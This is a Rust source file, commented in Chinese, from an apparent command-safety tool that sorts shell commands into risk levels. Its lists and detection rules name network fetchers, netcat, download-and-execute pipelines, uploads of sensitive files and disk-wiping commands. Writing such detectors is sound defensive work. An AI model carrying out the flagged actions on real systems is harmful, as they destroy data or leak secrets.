//! Shell 单个命令的风险规则（契约 6.2）。
//!
//! 输入是已还原的参数列表（[`Word`]），先剥掉包装命令（`sudo`、`env`、`command`、`nohup`、
//! `timeout`、`xargs` 等）再按真实命令名判定；命令名按 basename 且不区分大小写匹配，
//! 因此 `/bin/rm`、`\rm`、`"r"m`、`RM` 都按 `rm` 处理。
//!
//! 未识别命令取 **L3**（`unknown_command`）。取值理由：按契约第 1 节“未知风险按高风险处理”，
//! 且按契约 5.1 判定矩阵，自动主体在开发/测试环境会对 L2 直接放行，故未识别二进制不得低于 L3；
//! 已确认的只读命令不受影响。

use opskeel_core::{RiskCode, RiskLevel};

use crate::acc::Acc;
use crate::paths::{
    PathClass, ReadSensitivity, classify, escapes_parent, has_glob, is_sensitive_read,
    read_sensitivity,
};
use crate::redis::assess_redis;
use crate::shell::{Ctx, MAX_DEPTH, Stdin, Word, analyze_text, redirect_write, short};
use crate::sql::{SqlDialect, assess_sql};

use RiskCode as C;
use RiskLevel::{L1, L2, L3, L4};

/// 只读、按路径参数判断是否读取敏感文件的命令。
const FILE_READERS: &[&str] = &[
    "cat",
    "tac",
    "head",
    "tail",
    "less",
    "more",
    "most",
    "grep",
    "egrep",
    "fgrep",
    "rg",
    "ag",
    "ack",
    "zgrep",
    "zcat",
    "bzcat",
    "xzcat",
    "zless",
    "strings",
    "xxd",
    "hexdump",
    "od",
    "base64",
    "base32",
    "md5sum",
    "sha1sum",
    "sha256sum",
    "sha512sum",
    "cksum",
    "b2sum",
    "wc",
    "sort",
    "uniq",
    "cut",
    "paste",
    "join",
    "column",
    "nl",
    "fold",
    "fmt",
    "diff",
    "cmp",
    "comm",
    "file",
    "stat",
    "ls",
    "ll",
    "dir",
    "vdir",
    "tree",
    "du",
    "jq",
    "yq",
    "view",
    "look",
    "readlink",
    "realpath",
    "getfacl",
    "lsattr",
    "sha224sum",
    "sha384sum",
    "md5",
    "shasum",
];

/// 只读、不涉及文件内容的信息类命令。
const INFO_CMDS: &[&str] = &[
    "echo",
    "printf",
    "pwd",
    "whoami",
    "id",
    "groups",
    "uname",
    "hostname",
    "date",
    "cal",
    "uptime",
    "w",
    "who",
    "users",
    "last",
    "lastlog",
    "df",
    "free",
    "ps",
    "pgrep",
    "pidof",
    "top",
    "htop",
    "atop",
    "vmstat",
    "iostat",
    "mpstat",
    "pidstat",
    "sar",
    "netstat",
    "ss",
    "lsof",
    "ping",
    "ping6",
    "traceroute",
    "tracepath",
    "mtr",
    "dig",
    "nslookup",
    "host",
    "whois",
    "getent",
    "lscpu",
    "lsblk",
    "lsusb",
    "lspci",
    "lsmod",
    "blkid",
    "nproc",
    "arch",
    "which",
    "whereis",
    "type",
    "basename",
    "dirname",
    "seq",
    "sleep",
    "true",
    "false",
    ":",
    "test",
    "[",
    "[[",
    "cd",
    "pushd",
    "popd",
    "dirs",
    "exit",
    "return",
    "break",
    "continue",
    "shift",
    "wait",
    "jobs",
    "fg",
    "bg",
    "read",
    "let",
    "local",
    "export",
    "declare",
    "typeset",
    "readonly",
    "unset",
    "set",
    "umask",
    "ulimit",
    "hash",
    "getopts",
    "tput",
    "clear",
    "tty",
    "stty",
    "locale",
    "systemd-analyze",
    "uptime",
    "nice",
    "expr",
    "bc",
    "dc",
    "factor",
    "unalias",
    "times",
    "logname",
    "free",
    "tr",
    "yes",
    "sync",
    "systemd-detect-virt",
];

/// 解释器：执行任意代码。
const SHELLS: &[&str] = &[
    "sh", "bash", "zsh", "dash", "ksh", "mksh", "ash", "fish", "csh", "tcsh", "yash",
];

const INTERPRETERS: &[&str] = &[
    "perl",
    "ruby",
    "node",
    "nodejs",
    "php",
    "lua",
    "luajit",
    "deno",
    "bun",
    "tclsh",
    "wish",
    "pwsh",
    "powershell",
    "osascript",
    "rscript",
    "julia",
    "groovy",
    "irb",
    "awk-script",
];

/// 网络下载命令（管道下游若是解释器则视为执行远程脚本）。
const FETCHERS: &[&str] = &[
    "curl",
    "wget",
    "fetch",
    "aria2c",
    "http",
    "https",
    "xh",
    "lwp-request",
    "lynx",
    "links",
];

fn name_of(w: &Word) -> Option<String> {
    let s = w.as_static()?;
    if s.is_empty() || (s.contains(['*', '?', '[', '{', '}', '$', '`']) && s != "[" && s != "[[") {
        return None;
    }
    let base = s.rsplit('/').next().unwrap_or(s);
    if base.is_empty() {
        return None;
    }
    Some(base.to_ascii_lowercase())
}

/// 跳过选项，返回第一个非选项参数下标。`with_arg` 为需要额外参数的短 / 长选项。
fn skip_opts(args: &[Word], with_arg: &[&str]) -> usize {
    let mut i = 0;
    while i < args.len() {
        let Some(a) = args[i].as_static() else { break };
        if a == "--" {
            return i + 1;
        }
        if a.len() > 1 && a.starts_with('-') {
            if with_arg.contains(&a) {
                i += 2;
            } else {
                i += 1;
            }
            continue;
        }
        break;
    }
    i.min(args.len())
}

/// 非选项参数（遇到 `--` 后全部视为位置参数）。动态参数一并返回。
fn positionals(args: &[Word]) -> Vec<&Word> {
    let mut out = Vec::new();
    let mut end_opts = false;
    for a in args {
        match a.as_static() {
            Some("--") if !end_opts => end_opts = true,
            Some(s) if !end_opts && s.len() > 1 && s.starts_with('-') => {}
            _ => out.push(a),
        }
    }
    out
}

fn has_flag(args: &[Word], flags: &[&str]) -> bool {
    args.iter()
        .filter_map(Word::as_static)
        .any(|a| flags.contains(&a))
}

/// 短选项组（如 `-rf`）中是否含某字符，或存在某长选项。
fn has_short(args: &[Word], ch: char, long: &[&str]) -> bool {
    args.iter().filter_map(Word::as_static).any(|a| {
        (a.starts_with('-') && !a.starts_with("--") && a.len() > 1 && a[1..].contains(ch))
            || long
                .iter()
                .any(|l| a == *l || a.starts_with(&format!("{l}=")))
    })
}

fn has_fetch_hint(raw: &str) -> bool {
    let r = raw.to_ascii_lowercase();
    FETCHERS
        .iter()
        .filter(|f| f.len() > 4)
        .any(|f| r.contains(*f))
}

/// 分析一个命令（参数列表）；返回该命令是否为网络下载命令。
pub(crate) fn analyze_argv(argv: &[Word], ctx: &Ctx, acc: &mut Acc) -> bool {
    let Some(first) = argv.first() else {
        return false;
    };
    let Some(name) = name_of(first) else {
        acc.dynamic("命令名无法静态确定（含变量、命令替换或通配）");
        if has_fetch_hint(first.raw()) {
            acc.add(L3, C::RemoteScriptExec, "命令名来自网络下载内容");
        }
        return false;
    };
    let args = &argv[1..];
    let n = name.as_str();

    // ---- 包装命令：剥掉后分析真实命令 ----
    match n {
        "sudo" | "doas" | "pkexec" | "run0" => return priv_wrapper_cmd(n, args, ctx, acc),
        "su" => {
            su_cmd(args, ctx, acc);
            return false;
        }
        "command" | "builtin" => {
            if has_flag(args, &["-v", "-V"]) {
                return false;
            }
            let i = skip_opts(args, &[]);
            return analyze_argv(&args[i..], ctx, acc);
        }
        "exec" => {
            let i = skip_opts(args, &["-a"]);
            return analyze_argv(&args[i..], ctx, acc);
        }
        "nohup" | "setsid" | "time" | "unbuffer" | "caffeinate" | "catchsegv" | "proxychains"
        | "proxychains4" | "torsocks" | "firejail" | "busybox" => {
            let i = skip_opts(args, &["-w", "-i", "-t", "-s"]);
            return analyze_argv(&args[i..], ctx, acc);
        }
        "nice" | "ionice" | "chrt" | "taskset" | "numactl" | "cpulimit" | "stdbuf" => {
            let mut i = skip_opts(
                args,
                &[
                    "-n",
                    "-c",
                    "-p",
                    "-l",
                    "-i",
                    "-o",
                    "-e",
                    "--adjustment",
                    "-N",
                    "-m",
                ],
            );
            // chrt / taskset 的第一个位置参数是优先级 / CPU 掩码。
            if matches!(n, "chrt" | "taskset") && i < args.len() {
                i += 1;
            }
            return analyze_argv(&args[i..], ctx, acc);
        }
        "timeout" | "gtimeout" => {
            let i = skip_opts(args, &["-s", "-k", "--signal", "--kill-after"]);
            return analyze_argv(args.get(i + 1..).unwrap_or(&[]), ctx, acc);
        }
        "chroot" => {
            let i = skip_opts(args, &["--userspec", "--groups"]);
            let rest = args.get(i + 1..).unwrap_or(&[]);
            if rest.is_empty() {
                acc.add(L3, C::DynamicCode, "chroot 打开交互式 shell");
                return false;
            }
            return analyze_argv(rest, ctx, acc);
        }
        "flock" => {
            if let Some(k) = args
                .iter()
                .position(|a| matches!(a.as_static(), Some("-c" | "--command")))
            {
                if let Some(w) = args.get(k + 1) {
                    shell_string(w, ctx, acc);
                }
                return false;
            }
            let i = skip_opts(args, &["-w", "-E", "--timeout", "--conflict-exit-code"]);
            return analyze_argv(args.get(i + 1..).unwrap_or(&[]), ctx, acc);
        }
        "env" => return env_cmd(args, ctx, acc),
        "xargs" | "parallel" => {
            let i = skip_opts(
                args,
                &[
                    "-I",
                    "-i",
                    "-n",
                    "-P",
                    "-d",
                    "-E",
                    "-L",
                    "-s",
                    "-a",
                    "--arg-file",
                    "--delimiter",
                    "--max-args",
                    "--max-procs",
                    "--replace",
                    "-j",
                    "--jobs",
                ],
            );
            let mut inner: Vec<Word> = if i >= args.len() {
                vec![Word::Static("echo".into())]
            } else {
                args[i..].to_vec()
            };
            inner.push(Word::Dynamic("<xargs 从标准输入读入的参数>".into()));
            return analyze_argv(&inner, ctx, acc);
        }
        "watch" => {
            let i = skip_opts(args, &["-n", "--interval", "-d", "--differences"]);
            let rest = &args[i.min(args.len())..];
            if rest.len() == 1 {
                shell_string(&rest[0], ctx, acc);
            } else {
                analyze_argv(rest, ctx, acc);
            }
            return false;
        }
        "strace" | "ltrace" | "valgrind" | "gdb" | "perf" => {
            let i = skip_opts(args, &["-o", "-p", "-e", "-s", "-u", "-E", "-P", "-a"]);
            if i >= args.len() {
                acc.add(L2, C::UnknownCommand, format!("{n} 附加到进程"));
                return false;
            }
            return analyze_argv(&args[i..], ctx, acc);
        }
        _ => {}
    }

    if SHELLS.contains(&n) {
        shell_interp(n, args, ctx, acc);
        return false;
    }
    if INTERPRETERS.contains(&n) || n.starts_with("python") || n.starts_with("pypy") {
        other_interp(n, args, ctx, acc);
        return false;
    }
    if FETCHERS.contains(&n) {
        fetch_cmd(n, args, acc);
        return true;
    }
    if n.starts_with("mkfs") || n.starts_with("newfs") {
        acc.add(L4, C::DiskDestroy, format!("{n} 格式化磁盘或分区"));
        return false;
    }

    match n {
        // ---- 动态代码 ----
        "eval" => {
            acc.dynamic("eval 动态执行拼接的命令");
            let parts: Option<Vec<&str>> = args.iter().map(Word::as_static).collect();
            if let Some(parts) = parts {
                nested_text(&parts.join(" "), ctx, acc);
            }
        }
        "source" | "." => acc.dynamic(format!("{n} 执行脚本文件，内容不可知")),
        "alias" | "trap" | "complete" | "bind" | "enable" => {
            if !args.is_empty() && !has_flag(args, &["-p", "-l"]) {
                acc.dynamic(format!("{n} 定义会在之后执行的命令"));
            }
        }
        "ssh" | "mosh" | "autossh" => {
            let i = skip_opts(
                args,
                &[
                    "-p", "-i", "-l", "-o", "-F", "-J", "-L", "-R", "-D", "-E", "-b", "-c", "-m",
                    "-O", "-Q", "-S", "-W", "-w", "-B", "-e", "-I",
                ],
            );
            let rest = args.get(i + 1..).unwrap_or(&[]);
            acc.add(L3, C::DynamicCode, "通过 ssh 在远程主机执行命令");
            if !rest.is_empty() {
                let parts: Option<Vec<&str>> = rest.iter().map(Word::as_static).collect();
                match parts {
                    Some(p) => nested_text(&p.join(" "), ctx, acc),
                    None => acc.dynamic("ssh 远程命令无法静态确定"),
                }
            }
        }

        // ---- 删除 ----
        "rm" | "unlink" | "srm" | "trash" | "trash-put" | "gio" => rm_cmd(n, args, acc),
        "rmdir" => {
            let targets = positionals(args);
            delete_targets(n, &targets, false, acc);
        }
        "shred" | "wipe" => {
            let targets = positionals(args);
            for t in &targets {
                match t.as_static().map(classify) {
                    Some(PathClass::Device) | None => {
                        acc.add(L4, C::DiskDestroy, format!("{n} 覆写设备或无法确定的目标"))
                    }
                    _ => {}
                }
            }
            delete_targets(n, &targets, has_short(args, 'r', &["--recursive"]), acc);
        }
        "find" => find_cmd(args, ctx, acc),

        // ---- 磁盘 ----
        "dd" => dd_cmd(args, acc),
        "mke2fs" | "mkswap" | "wipefs" | "mkntfs" | "mkdosfs" | "mkexfatfs" | "blkdiscard"
        | "lvremove" | "vgremove" | "pvremove" | "mdadm" | "cryptsetup" => {
            acc.add(L4, C::DiskDestroy, format!("{n} 可能破坏磁盘或文件系统"));
        }
        "fdisk" | "sfdisk" | "gdisk" | "sgdisk" | "cfdisk" | "parted" => {
            if has_flag(args, &["-l", "--list", "print", "-p", "--print"]) {
                acc.add(L1, C::SensitiveRead, format!("{n} 读取分区表"));
            } else {
                acc.add(L4, C::DiskDestroy, format!("{n} 修改分区表"));
            }
        }
        "zpool" | "zfs" => {
            let sub = first_pos(args);
            if matches!(sub.as_deref(), Some("destroy" | "labelclear" | "rollback")) {
                acc.add(L4, C::DiskDestroy, format!("{n} 销毁存储池或数据集"));
            } else if matches!(sub.as_deref(), Some("list" | "status" | "get" | "iostat")) {
            } else {
                acc.add(L3, C::ServiceControl, format!("{n} 变更存储配置"));
            }
        }
        "diskutil" => {
            let sub = first_pos(args).unwrap_or_default();
            if sub.starts_with("erase")
                || sub.contains("partition")
                || sub.contains("secureerase")
                || (sub.ends_with("disk") && sub != "listdisk")
            {
                acc.add(L4, C::DiskDestroy, "diskutil 擦除或重新分区磁盘");
            } else if !matches!(sub.as_str(), "list" | "info" | "activity" | "") {
                acc.add(L3, C::ServiceControl, "diskutil 变更卷状态");
            }
        }

        // ---- 服务与进程 ----
        "systemctl" => systemctl(args, acc),
        "service" | "rc-service" => service_cmd(n, args, acc),
        "shutdown" | "reboot" | "halt" | "poweroff" | "init" | "telinit" | "pm-suspend"
        | "launchctl" | "initctl" | "supervisorctl" | "pg_ctl" | "nginx" | "apachectl"
        | "httpd" => service_like(n, args, acc),
        "kill" => kill_cmd(args, acc),
        "pkill" | "killall" | "skill" | "xkill" | "killall5" => {
            if has_flag(args, &["-l", "-L", "--list", "--table"]) {
            } else {
                acc.add(L3, C::ProcessKill, format!("{n} 终止进程"));
            }
        }
        // ---- JVM 与网络只读排障（ADR-001 §2.2） ----
        "jstack" => jstack_cmd(args, acc),
        "jstat" => jstat_cmd(args, acc),
        "jcmd" => jcmd_cmd(args, acc),
        "jmap" => jmap_cmd(args, acc),
        "arthas" | "as.sh" | "arthas-boot" | "arthas-client" => arthas_cmd(n, args, acc),
        "nc" | "netcat" | "ncat" => nc_cmd(n, args, acc),
        "docker" | "podman" | "nerdctl" => docker(n, args, acc),
        "docker-compose" | "podman-compose" => compose(args, acc),
        "kubectl" | "oc" | "k3s" => kubectl(n, args, acc),
        "helm" => {
            let sub = first_pos(args).unwrap_or_default();
            match sub.as_str() {
                "list" | "ls" | "status" | "get" | "history" | "show" | "search" | "version"
                | "template" | "lint" | "env" => {}
                "uninstall" | "delete" | "del" | "rollback" => {
                    acc.add(L3, C::ServiceControl, "helm 卸载或回滚发布")
                }
                _ => acc.add(L3, C::ServiceControl, "helm 变更集群发布"),
            }
        }

        // ---- 网络与系统配置 ----
        "iptables" | "ip6tables" | "ebtables" | "arptables" => {
            let has_dynamic = args.iter().any(|a| a.as_static().is_none());
            let writes = has_dynamic
                || args.iter().filter_map(Word::as_static).any(|a| {
                    (a.starts_with('-')
                        && !a.starts_with("--")
                        && a.len() >= 2
                        && a[1..].chars().any(|c| "AIDRFXPNZE".contains(c)))
                        || a.starts_with("--append")
                        || a.starts_with("--insert")
                        || a.starts_with("--delete")
                        || a.starts_with("--replace")
                        || a.starts_with("--flush")
                        || a.starts_with("--policy")
                        || a.starts_with("--new")
                        || a.starts_with("--rename-chain")
                        || a.starts_with("--zero")
                });
            if writes {
                acc.add(L3, C::ServiceControl, format!("{n} 修改防火墙规则"));
            } else {
                acc.add(L1, C::SensitiveRead, format!("{n} 读取防火墙规则"));
            }
        }
        "iptables-save" | "ip6tables-save" => {
            acc.add(L1, C::SensitiveRead, "导出防火墙规则");
        }
        "iptables-restore" | "ip6tables-restore" => {
            acc.add(L3, C::ServiceControl, "整体替换防火墙规则");
        }
        "ufw" | "nft" | "firewall-cmd" | "pfctl" => {
            let ro = !args.is_empty()
                && args.iter().all(|w| {
                    w.as_static().is_some_and(|a| {
                        matches!(
                            a,
                            "status" | "show" | "list" | "version" | "-s" | "--state" | "-a"
                        ) || a.starts_with("--list")
                            || a.starts_with("--get")
                            || a.starts_with("--query")
                            || a == "verbose"
                            || a == "numbered"
                            || a == "ruleset"
                            || a == "-sr"
                    })
                });
            if ro {
                acc.add(L1, C::SensitiveRead, format!("{n} 读取防火墙状态"));
            } else {
                acc.add(L3, C::ServiceControl, format!("{n} 修改防火墙配置"));
            }
        }
        "ip" => {
            let w = [
                "add", "del", "delete", "set", "flush", "change", "replace", "append",
            ];
            if args
                .iter()
                .filter_map(Word::as_static)
                .any(|a| w.contains(&a))
            {
                acc.add(L3, C::ServiceControl, "ip 修改网络配置");
            }
        }
        "ifconfig" | "route" | "ifdown" | "ifup" | "nmcli" | "netplan" | "brctl" => {
            let ro = args.is_empty()
                || (n == "ifconfig" && args.len() == 1)
                || (n == "route" && has_flag(args, &["-n"]) && args.len() == 1)
                || (n == "nmcli"
                    && args.iter().filter_map(Word::as_static).all(|a| {
                        matches!(
                            a,
                            "general"
                                | "device"
                                | "connection"
                                | "show"
                                | "status"
                                | "dev"
                                | "con"
                                | "g"
                                | "d"
                                | "c"
                        )
                    }));
            if !ro {
                acc.add(L3, C::ServiceControl, format!("{n} 修改网络配置"));
            }
        }
        "sysctl" => {
            if has_flag(args, &["-w", "-p", "--system", "--load"])
                || args
                    .iter()
                    .filter_map(Word::as_static)
                    .any(|a| a.contains('='))
            {
                acc.add(L3, C::ServiceControl, "sysctl 修改内核参数");
            }
        }
        "modprobe" | "insmod" | "rmmod" | "kextload" | "kextunload" => {
            acc.add(L3, C::ServiceControl, format!("{n} 加载或卸载内核模块"));
        }
        "hostnamectl" | "timedatectl" | "localectl" | "loginctl" => {
            let sub = first_pos(args).unwrap_or_default();
            if sub.starts_with("set")
                || matches!(
                    sub.as_str(),
                    "terminate-session" | "kill-session" | "kill-user" | "terminate-user"
                )
            {
                acc.add(L3, C::ServiceControl, format!("{n} {sub} 修改系统配置"));
            }
        }
        "mount" | "umount" | "swapon" | "swapoff" | "losetup" => {
            if !(n == "mount" && args.is_empty())
                && !has_flag(args, &["-l", "--show", "-s", "--summary"])
            {
                acc.add(L3, C::ServiceControl, format!("{n} 挂载或卸载文件系统"));
            }
        }
        "crontab" => {
            if has_short(args, 'r', &[]) {
                acc.add(L3, C::ServiceControl, "crontab -r 删除全部定时任务");
            } else if has_short(args, 'l', &[]) {
            } else {
                acc.add(L2, C::FileWrite, "crontab 修改定时任务");
            }
        }
        "at" | "batch" | "systemd-run" => {
            acc.dynamic(format!("{n} 安排之后执行的命令，内容不可知"));
        }

        // ---- 账户与权限 ----
        "useradd" | "userdel" | "usermod" | "passwd" | "chpasswd" | "groupadd" | "groupdel"
        | "groupmod" | "gpasswd" | "adduser" | "deluser" | "addgroup" | "delgroup" | "chage"
        | "visudo" | "vipw" | "vigr" | "newusers" | "dscl" | "sysadminctl" => {
            acc.add(L3, C::PrivilegeChange, format!("{n} 修改系统账户或权限"));
        }
        "chmod" | "chown" | "chgrp" | "chattr" | "setfacl" | "chflags" | "chcon" | "setfattr" => {
            perm_cmd(n, args, acc)
        }

        // ---- 文件写 ----
        "cp"
        | "mv"
        | "ln"
        | "install"
        | "touch"
        | "mkdir"
        | "tee"
        | "truncate"
        | "rename"
        | "tar"
        | "unzip"
        | "gunzip"
        | "gzip"
        | "bzip2"
        | "bunzip2"
        | "xz"
        | "unxz"
        | "zip"
        | "7z"
        | "patch"
        | "split"
        | "csplit"
        | "mktemp"
        | "mkfifo"
        | "mknod"
        | "rsync"
        | "scp"
        | "sftp"
        | "ditto"
        | "cpio"
        | "logrotate"
        | "vi"
        | "vim"
        | "nvim"
        | "nano"
        | "emacs"
        | "ed"
        | "ex"
        | "pico"
        | "joe"
        | "mcedit"
        | "dos2unix"
        | "unix2dos"
        | "iconv"
        | "convert"
        | "ffmpeg"
        | "git-lfs"
        | "update-alternatives"
        | "ldconfig"
        | "locale-gen"
        | "update-grub"
        | "grub-install"
        | "fallocate" => write_cmd(n, args, acc),
        "sed" | "gsed" => {
            if has_short(args, 'i', &["--in-place"]) {
                write_cmd(n, args, acc);
            } else {
                read_paths(n, args, acc);
            }
        }
        "sort" if has_flag(args, &["-o", "--output"]) => write_cmd(n, args, acc),
        "awk" | "gawk" | "mawk" | "nawk" => awk_cmd(n, args, acc),
        "git" => git_cmd(args, acc),
        "journalctl" => {
            if args.iter().filter_map(Word::as_static).any(|a| {
                a.starts_with("--vacuum")
                    || a == "--rotate"
                    || a == "--flush"
                    || a == "--relinquish-var"
            }) {
                acc.add(L2, C::FileWrite, "journalctl 清理或轮转日志");
            }
        }
        "dmesg" => {
            if has_flag(args, &["-c", "-C", "--clear", "--read-clear"]) {
                acc.add(L2, C::FileWrite, "dmesg 清空内核日志");
            }
        }
        "env-dump" | "printenv" | "set-dump" => {
            acc.add(L1, C::SensitiveRead, "输出环境变量，可能含凭据");
        }
        "history" => {
            if has_flag(args, &["-c", "-d", "-w", "-r", "-a", "-n"]) {
                acc.add(L2, C::FileWrite, "history 修改命令历史");
            } else {
                acc.add(L1, C::SensitiveRead, "读取命令历史，可能含凭据");
            }
        }

        // ---- 数据库与 Redis 客户端：交给对应的分析器 ----
        "mysql" | "mariadb" => db_client(SqlDialect::MySql, args, ctx, acc, &["-e", "--execute"]),
        "psql" => db_client(SqlDialect::Postgres, args, ctx, acc, &["-c", "--command"]),
        "sqlite3" | "sqlite" => sqlite_client(args, ctx, acc),
        "redis-cli" | "valkey-cli" | "keydb-cli" => redis_client(args, ctx, acc),
        "mysqldump" | "mariadb-dump" | "pg_dump" | "pg_dumpall" | "mongodump" => {
            acc.add(L1, C::FullTableScan, format!("{n} 导出整库数据"));
        }
        "dropdb" | "dropuser" => acc.add(L4, C::DropObject, format!("{n} 删除数据库或角色")),
        "mysqladmin" | "mariadb-admin" => {
            let pos: Vec<String> = positionals(args)
                .iter()
                .filter_map(|w| w.as_static().map(str::to_ascii_lowercase))
                .collect();
            if pos.iter().any(|p| p == "drop") {
                acc.add(L4, C::DropObject, "mysqladmin drop 删除数据库");
            } else if pos.iter().any(|p| p == "shutdown") {
                acc.add(L4, C::ServerAdmin, "mysqladmin shutdown 关闭数据库");
            } else if pos.iter().any(|p| {
                p.starts_with("flush")
                    || p == "kill"
                    || p == "password"
                    || p == "reload"
                    || p == "refresh"
            }) {
                acc.add(L3, C::ServerAdmin, "mysqladmin 修改服务端状态");
            }
        }

        // ---- 包管理 ----
        "apt" | "apt-get" | "yum" | "dnf" | "zypper" | "apk" | "pacman" | "brew" | "snap"
        | "port" | "pkg" | "dpkg" | "rpm" | "flatpak" => {
            let sub = first_pos(args).unwrap_or_default();
            let ro = matches!(
                sub.as_str(),
                "list"
                    | "search"
                    | "show"
                    | "info"
                    | "policy"
                    | "--version"
                    | "-l"
                    | "-q"
                    | "-qa"
                    | "query"
                    | "madison"
                    | "depends"
                    | "rdepends"
                    | "check-update"
            ) || (has_flag(
                args,
                &[
                    "-l", "-L", "-q", "-qa", "-Q", "-Qi", "-Ss", "--list", "--status", "-s",
                ],
            ) && !has_flag(args, &["-i", "-r", "-P", "-e", "-U", "-S", "-R"]));
            if !ro {
                acc.add(
                    L3,
                    C::ServiceControl,
                    format!("{n} 变更系统软件包（会执行安装脚本）"),
                );
            }
        }
        "pip" | "pip3" | "npm" | "pnpm" | "yarn" | "gem" | "cargo" | "go" | "composer"
        | "bundle" | "npx" | "pipx" | "uv" | "conda" | "make" | "cmake" | "ninja" | "mvn"
        | "gradle" => {
            let sub = first_pos(args).unwrap_or_default();
            if matches!(
                sub.as_str(),
                "list"
                    | "show"
                    | "freeze"
                    | "ls"
                    | "view"
                    | "info"
                    | "search"
                    | "outdated"
                    | "version"
                    | "--version"
                    | "-v"
                    | "-V"
                    | "check"
                    | "config"
            ) {
            } else {
                acc.add(
                    L3,
                    C::DynamicCode,
                    format!("{n} 执行构建或安装脚本，内容不可知"),
                );
            }
        }

        // ---- 只读 ----
        _ if FILE_READERS.contains(&n) => read_paths(n, args, acc),
        _ if INFO_CMDS.contains(&n) => {}

        _ => acc.add(
            L3,
            C::UnknownCommand,
            format!("未识别的命令 {}，按高风险处理", short(n)),
        ),
    }
    false
}

fn first_pos(args: &[Word]) -> Option<String> {
    positionals(args)
        .first()
        .and_then(|w| w.as_static())
        .map(str::to_ascii_lowercase)
}

/// 递归分析嵌套 shell 文本（深度 +1）。
fn nested_text(text: &str, ctx: &Ctx, acc: &mut Acc) {
    if ctx.depth + 1 > MAX_DEPTH {
        acc.dynamic("嵌套执行层数过深，无法继续静态分析");
        return;
    }
    analyze_text(text, ctx.depth + 1, acc);
}

/// `bash -c <script>` 一类的脚本参数。
fn shell_string(w: &Word, ctx: &Ctx, acc: &mut Acc) {
    match w {
        Word::Static(s) => nested_text(s, ctx, acc),
        Word::Dynamic(raw) => {
            acc.dynamic("执行的脚本内容无法静态确定（含变量或命令替换）");
            if has_fetch_hint(raw) {
                acc.add(L3, C::RemoteScriptExec, "执行从网络下载的脚本内容");
            }
        }
    }
}

/// 解释器从标准输入读取脚本时的判定。`analyze_body` 为 true 时把 here-doc 正文当 shell 分析。
fn stdin_script(n: &str, ctx: &Ctx, acc: &mut Acc, analyze_body: bool) {
    match &ctx.stdin {
        Stdin::Network => acc.add(
            L3,
            C::RemoteScriptExec,
            format!("下载内容直接交给 {n} 执行，内容不可知"),
        ),
        Stdin::Script(w) => {
            if analyze_body {
                if let Word::Dynamic(raw) = w {
                    acc.dynamic("here-doc 脚本含变量或命令替换");
                    nested_text(raw, ctx, acc);
                } else {
                    shell_string(w, ctx, acc);
                }
            } else {
                acc.dynamic(format!("{n} 执行 here-doc 中的脚本"));
            }
        }
        Stdin::Inherit => acc.dynamic(format!("{n} 从标准输入读取脚本，内容不可知")),
    }
}

fn shell_interp(n: &str, args: &[Word], ctx: &Ctx, acc: &mut Acc) {
    if !args.is_empty()
        && args
            .iter()
            .all(|a| matches!(a.as_static(), Some("--version" | "--help" | "-n")))
    {
        return;
    }
    let has_c = args
        .iter()
        .filter_map(Word::as_static)
        .take_while(|a| a.starts_with('-') || a.starts_with('+'))
        .any(|a| !a.starts_with("--") && a.contains('c'));
    let i = skip_opts(args, &["-o", "-O", "+o", "+O", "--rcfile", "--init-file"]);
    if has_c {
        match args.get(i) {
            Some(w) => {
                let mut sub = Acc::new();
                shell_string(w, ctx, &mut sub);
                // 经由 `sh -c` / `bash -c` 包裹时取消规则 4 提权豁免，避免 `sudo sh -c ...` 绕过分级表。
                sub.disallow_priv_exemption();
                acc.merge(sub);
            }
            None => acc.dynamic(format!("{n} -c 缺少脚本参数")),
        }
        return;
    }
    match args.get(i) {
        None => stdin_script(n, ctx, acc, true),
        Some(w) if w.as_static() == Some("-") || w.as_static() == Some("/dev/stdin") => {
            stdin_script(n, ctx, acc, true)
        }
        Some(Word::Dynamic(raw)) => {
            acc.dynamic(format!("{n} 执行的脚本来源无法静态确定"));
            if has_fetch_hint(raw) {
                acc.add(L3, C::RemoteScriptExec, "执行从网络下载的脚本");
            }
        }
        Some(Word::Static(p)) => acc.dynamic(format!("{n} 执行脚本文件 {}，内容不可知", short(p))),
    }
}

fn other_interp(n: &str, args: &[Word], ctx: &Ctx, acc: &mut Acc) {
    if !args.is_empty()
        && args.iter().all(|a| {
            matches!(
                a.as_static(),
                Some("--version" | "-V" | "-v" | "--help" | "-h")
            )
        })
    {
        return;
    }
    let code_flag = has_flag(args, &["-c", "-e", "-E", "-r", "--eval", "-m", "-x", "-p"]);
    if code_flag {
        acc.dynamic(format!("{n} 执行内联代码，内容不可知"));
        if args.iter().any(|a| has_fetch_hint(a.raw())) {
            acc.add(L3, C::RemoteScriptExec, "执行从网络下载的代码");
        }
        return;
    }
    let pos = positionals(args);
    match pos.first() {
        None => stdin_script(n, ctx, acc, false),
        Some(w) if w.as_static() == Some("-") => stdin_script(n, ctx, acc, false),
        Some(w) => {
            acc.dynamic(format!("{n} 执行脚本文件，内容不可知"));
            if has_fetch_hint(w.raw()) {
                acc.add(L3, C::RemoteScriptExec, "执行从网络下载的脚本");
            }
        }
    }
}

fn fetch_cmd(n: &str, args: &[Word], acc: &mut Acc) {
    let statics: Vec<&str> = args.iter().filter_map(Word::as_static).collect();
    if n == "wget" {
        let to_stdout = statics.windows(2).any(|w| w[0] == "-O" && w[1] == "-")
            || statics.iter().any(|a| {
                *a == "-O-"
                    || *a == "-qO-"
                    || *a == "-qO"
                    || *a == "--output-document=-"
                    || *a == "--spider"
            });
        if !to_stdout {
            acc.add(L2, C::FileWrite, "wget 下载文件到本地");
        }
    } else {
        let writes_file = statics.iter().any(|a| {
            matches!(
                *a,
                "-o" | "-O" | "--output" | "--remote-name" | "--remote-name-all" | "-J"
            ) || (a.starts_with("-")
                && !a.starts_with("--")
                && (a.ends_with('o') || a.ends_with('O'))
                && a.len() <= 4)
        });
        if writes_file {
            acc.add(L2, C::FileWrite, format!("{n} 下载文件到本地"));
        }
        let remote_write = statics.windows(2).any(|w| {
            matches!(w[0], "-X" | "--request")
                && !matches!(
                    w[1].to_ascii_uppercase().as_str(),
                    "GET" | "HEAD" | "OPTIONS"
                )
        }) || statics.iter().any(|a| {
            a.starts_with("--data")
                || matches!(
                    *a,
                    "-d" | "-F" | "--form" | "-T" | "--upload-file" | "--json"
                )
        });
        if remote_write {
            acc.add(L2, C::FileWrite, format!("{n} 向远端发送写请求"));
        }
    }
    for a in args {
        if let Some(p) = a.as_static().and_then(|s| s.strip_prefix('@'))
            && is_sensitive_read(p)
        {
            acc.add(L1, C::SensitiveRead, format!("上传敏感文件 {}", short(p)));
        }
    }
}

